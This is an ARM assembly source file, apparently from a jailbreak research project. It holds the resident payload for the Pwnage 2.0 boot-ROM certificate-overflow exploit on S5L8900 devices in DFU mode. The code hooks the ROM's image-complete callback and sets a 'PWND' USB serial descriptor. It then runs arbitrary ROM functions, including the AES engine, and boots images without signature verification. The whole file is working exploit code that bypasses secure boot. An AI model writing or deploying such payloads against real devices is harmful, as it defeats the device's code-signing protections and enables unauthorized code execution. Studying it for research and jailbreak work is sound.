@ S5L8900 resident pwned-DFU payload (Pwnage 2.0 carrier body), NyanSatan/S5L8442Pwnage2
@ model: the cert overflow returns into _start, running in place at the DFU buffer + 0x800
@ with the MMU on and USB alive.
@  - installer (_start): copies the resident block to HOOK_RELOC, installs the hook as the
@    image-complete callback and the pwned serial descriptor, then resumes the ROM's reject
@    path back to dfuIDLE.
@  - hook: 'exec' (A4 dfuexec ABI), IMG1 "8900" (boot without verify), else raw boot.
@ struct = *(0x2202bff8), handle = *(struct+0x8ec).

    .set G_STRUCTPP,     0x2202bff8
    .set OFF_HANDLE,     0x8ec
    .set OFF_READY,      0x2c         @ image-ready flag
    .set OFF_ENTRY,      0x30         @ entry offset the DFU main loop jumps to
    .set OFF_IMGCB,      0x28         @ image-complete callback
    .set OFF_STRARR,     0x80         @ string-descriptor pointer array
    .set SERIAL_SLOT,    0x0c         @ [iSerialNumber = 3]
    .set H_BUF,          0x2c         @ handle: receive buffer
    .set H_PHASE,        0x38         @ handle: 0 = header phase

    .set FN_MEMCPY,      0x2000a61c
    .set FN_IMG1_RELOC,  0x20000b88   @ (hdr, body): hdr -> 0x22020000, body -> 0x22000000

    @ FN_AES only kicks the engine; the ROM's own decrypt brackets it with these.
    .set FN_AES,         0x200023d4   @ == config aes_crypto_cmd
    .set FN_AES_CLK,     0x200024b4
    .set FN_AES_IRQ,     0x20001f1c   @ register + enable IRQ 0x27
    .set FN_AES_WAIT,    0x200022b8   @ clears engine state; returns 0
    .set OFF_AESDONE,    0x98         @ done flag, set by the IRQ 0x27 ISR
    .set AES_WAIT_BUDGET, 0x01000000
    .set AES_TIMEOUT,    0xDEAD0001   @ host AES_TIMEOUT_8900

    .set RESUME_LR,      0x20004074   @ FUN_20003b78 after the callback: cmn r0,#1
    .set SAVED_LR,       0x20004074
    .set RESUME_R5,      0x2202bff8
    @ Between the header-relocate area (<= 0x22020800) and the EP0 buffer, off the stack.
    .set HOOK_RELOC,     0x22021000

    .set EXEC_MAGIC,     0x65786563   @ 'exec'
    .set IMG1_MAGIC,     0x30303938   @ '8900'

    .text
    .arm
    .global _start
_start:
    ldr     r0, =HOOK_RELOC
    ldr     r1, =resident_start
    ldr     r2, =resident_end
    sub     r2, r2, r1
    ldr     r3, =FN_MEMCPY
    blx     r3

    ldr     r4, =HOOK_RELOC
    ldr     r0, =resident_start
    sub     r4, r4, r0                  @ reloc delta
    ldr     r0, =G_STRUCTPP
    ldr     r0, [r0]
    ldr     r1, =image_complete
    add     r1, r1, r4
    str     r1, [r0, #OFF_IMGCB]
    ldr     r1, [r0, #OFF_STRARR]
    ldr     r2, =pwned_serial_desc
    add     r2, r2, r4
    str     r2, [r1, #SERIAL_SLOT]

    @ Find the callback's saved LR on the stack and resume the reject path from there.
    mov     r4, sp
    ldr     r5, =SAVED_LR
    mov     r6, #0x2000
1:  ldr     r0, [r4]
    cmp     r0, r5
    beq     2f
    add     r4, r4, #4
    subs    r6, r6, #4
    bne     1b
    b       .
2:  add     sp, r4, #4
    mvn     r0, #0
    @ The reject path stores r4 -> bStatus, r6 -> bState: use the ROM's values
    @ (errVERIFY, dfuIDLE) or stock tools see a garbage state.
    mov     r4, #7
    mov     r6, #2
    ldr     r5, =RESUME_R5
    ldr     pc, =RESUME_LR
    .ltorg

@ Resident block: copied to HOOK_RELOC, so it must be position-independent and hold its
@ own literal pool.
    .align 5
resident_start:

image_complete:
    push    {r4, r5, r6, lr}
    ldr     r5, =G_STRUCTPP
    ldr     r5, [r5]
    ldr     r6, [r5, #OFF_HANDLE]
    ldrb    r0, [r6, #H_PHASE]
    cmp     r0, #0
    bne     ic_full
    mov     r0, #1                      @ header phase: mark ready, as the ROM does
    str     r0, [r5, #OFF_READY]
    mov     r0, #0
    pop     {r4, r5, r6, pc}

ic_full:
    ldr     r4, [r6, #H_BUF]
    ldr     r0, [r4]
    ldr     r1, =EXEC_MAGIC
    cmp     r0, r1
    beq     ic_exec
    ldr     r1, =IMG1_MAGIC
    cmp     r0, r1
    beq     ic_img1
    mov     r6, #0                      @ raw image: entry 0
    b       ic_boot

@ [0] magic, [4] func, [8..0x20] args; retval -> [4], magic cleared.
ic_exec:
    ldr     ip, [r4, #0x04]
    ldr     r0, =FN_AES
    subs    r6, ip, r0                  @ r6 == 0 iff AES
    bne     1f
    ldr     r3, =FN_AES_CLK
    blx     r3
    ldr     r3, =FN_AES_IRQ
    blx     r3
1:  sub     sp, sp, #0x10               @ stacked args 5..7
    ldr     r0, [r4, #0x08]
    ldr     r1, [r4, #0x0c]
    ldr     r2, [r4, #0x10]
    ldr     r3, [r4, #0x14]
    ldr     ip, [r4, #0x18]
    str     ip, [sp]
    ldr     ip, [r4, #0x1c]
    str     ip, [sp, #4]
    ldr     ip, [r4, #0x20]
    str     ip, [sp, #8]
    ldr     ip, [r4, #0x04]
    blx     ip
    add     sp, sp, #0x10
    cmp     r6, #0
    bne     2f
    @ Bounded wait so a stuck engine can't wedge the device.
    ldr     r2, =AES_WAIT_BUDGET
3:  ldr     r0, [r5, #OFF_AESDONE]
    cmp     r0, #0
    bne     4f
    subs    r2, r2, #1
    bne     3b
    ldr     r0, =AES_TIMEOUT
    b       2f
4:  ldr     r3, =FN_AES_WAIT
    blx     r3
2:  str     r0, [r4, #0x04]
    mov     r0, #0
    str     r0, [r4]
    @ ROM UPLOAD serves *(struct+8), not this buffer.
    ldr     r0, [r5, #0x08]
    mov     r1, r4
    mov     r2, #0x80
    ldr     r3, =FN_MEMCPY
    blx     r3
    mvn     r0, #0                      @ reject -> dfuIDLE
    pop     {r4, r5, r6, pc}

ic_img1:
    ldr     r6, [r4, #0x08]            @ entry, before the relocate overwrites the header
    mov     r0, r4
    add     r1, r4, #0x800
    ldr     r3, =FN_IMG1_RELOC
    blx     r3

@ As the ROM does after a verified image: the DFU main loop then jumps to buffer + entry.
ic_boot:
    str     r6, [r5, #OFF_ENTRY]
    mov     r0, #1
    str     r0, [r5, #OFF_READY]
    mov     r0, #0
    pop     {r4, r5, r6, pc}

    .ltorg
    .align 2
@ "89000000000001 PWND:[pwnage2]" (UTF-16LE)
pwned_serial_desc:
    .byte 0x3c, 0x03
    .short '8','9','0','0','0','0','0','0','0','0','0','0','0','1',' '
    .short 'P','W','N','D',':','[','p','w','n','a','g','e','2',']'
    .align 5
resident_end:
